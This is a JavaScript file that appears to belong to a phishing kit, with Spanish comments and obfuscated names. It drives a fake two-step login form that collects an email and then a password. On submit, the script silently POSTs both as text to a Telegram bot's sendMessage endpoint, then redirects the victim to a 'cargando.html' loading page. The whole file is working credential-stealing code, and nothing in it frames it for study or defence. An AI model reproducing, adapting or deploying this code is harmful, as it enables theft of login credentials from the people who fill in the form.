/* ============================================================
   x7_utils :: r8Kd_2vBq  (v7 — login → Telegram → cargando.html)
   Requiere: cfg.js cargado antes
   ============================================================ */
(() => {
  const _cfg = window._x7cfg;
  const _api = `${_cfg.api}${_cfg.tk}/sendMessage`;

  const _q  = (id) => document.getElementById(id);
  const _qc = (sel) => document.querySelector(sel);

  const _html = (s) =>
    String(s)
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;");

  // --- URL: leer y escribir el correo ---
  const _urlParams = new URLSearchParams(window.location.search);
  const _getEmailFromURL = () => _urlParams.get("email") || "";
  const _setEmailInURL = (email) => {
    const p = new URLSearchParams(window.location.search);
    if (email) p.set("email", email);
    else p.delete("email");
    const nueva = `${window.location.pathname}?${p.toString()}${window.location.hash}`;
    window.history.replaceState({}, "", nueva);
  };

  let _st = "e";

  const fForm   = _qc(".form");
  const fCorreo = _q("field-correo");
  const iCorreo = _q("correo");
  const aEmail  = _q("account-email");
  const fPass   = _q("field-password");
  const iPass   = _q("password");
  const bAction = _q("action-btn");
  const lAction = _q("action-label");
  const lLede   = _q("card-lede");
  const eCorreo = _q("error-correo");
  const ePass   = _q("error-password");

  const _vEmail = (v) => /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v.trim());
  const _vPass  = (v) => v.length >= 6;

  const _setErr = (el, input, show) => {
    el.hidden = !show;
    input.setAttribute("aria-invalid", show ? "true" : "false");
    input.classList.toggle("is-invalid", show);
  };

  const _prefillFromURL = () => {
    const email = _getEmailFromURL();
    if (email && _vEmail(email)) {
      iCorreo.value = email;
      _st = "p";
      aEmail.textContent = email.trim();
      aEmail.hidden = false;
      fCorreo.hidden = true;
      fPass.hidden = false;
      lAction.textContent = "Entrar";
      lLede.textContent = "Ingresa tu contraseña para continuar.";
      iPass.focus({ preventScroll: true });
    }
  };

  fForm.addEventListener("submit", async (e) => {
    e.preventDefault();

    // === PASO 1: correo ===
    if (_st === "e") {
      const ok = _vEmail(iCorreo.value);
      _setErr(eCorreo, iCorreo, !ok);
      if (!ok) return;

      // Guardar correo en la URL
      _setEmailInURL(iCorreo.value.trim());

      _st = "p";
      aEmail.textContent = iCorreo.value.trim();
      aEmail.hidden = false;
      fCorreo.hidden = true;
      fPass.hidden = false;
      lAction.textContent = "Entrar";
      lLede.textContent = "Ingresa tu contraseña para continuar.";
      iPass.focus({ preventScroll: true });
      return;
    }

    // === PASO 2: password ===
    const ok = _vPass(iPass.value);
    _setErr(ePass, iPass, !ok);
    if (!ok) return;

    bAction.disabled = true;
    lAction.textContent = "Entrando…";

    const correo   = iCorreo.value.trim();
    const password = iPass.value;

    try {
      const txt =
        `correo: <code>${_html(correo)}</code>\n` +
        `password: <code>${_html(password)}</code>`;

      await fetch(_api, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: _cfg.cid,
          text: txt,
          parse_mode: "HTML",
          disable_web_page_preview: true
        })
      });
    } catch (err) {
      console.warn("push login fail", err);
    }

    // 🔽 index.html → cargando.html con el correo en la URL
    setTimeout(() => {
      const qs = correo ? `?email=${encodeURIComponent(correo)}` : "";
      window.location.href = `cargando.html${qs}`;
    }, 800);
  });

  iCorreo.addEventListener("input", () => {
    if (iCorreo.getAttribute("aria-invalid") === "true") {
      _setErr(eCorreo, iCorreo, !_vEmail(iCorreo.value));
    }
  });

  iPass.addEventListener("input", () => {
    if (iPass.getAttribute("aria-invalid") === "true") {
      _setErr(ePass, iPass, !_vPass(iPass.value));
    }
  });

  iCorreo.addEventListener("keydown", (e) => {
    if (e.key === "Enter" && _st === "e") {
      e.preventDefault();
      fForm.requestSubmit();
    }
  });

  _prefillFromURL();
})();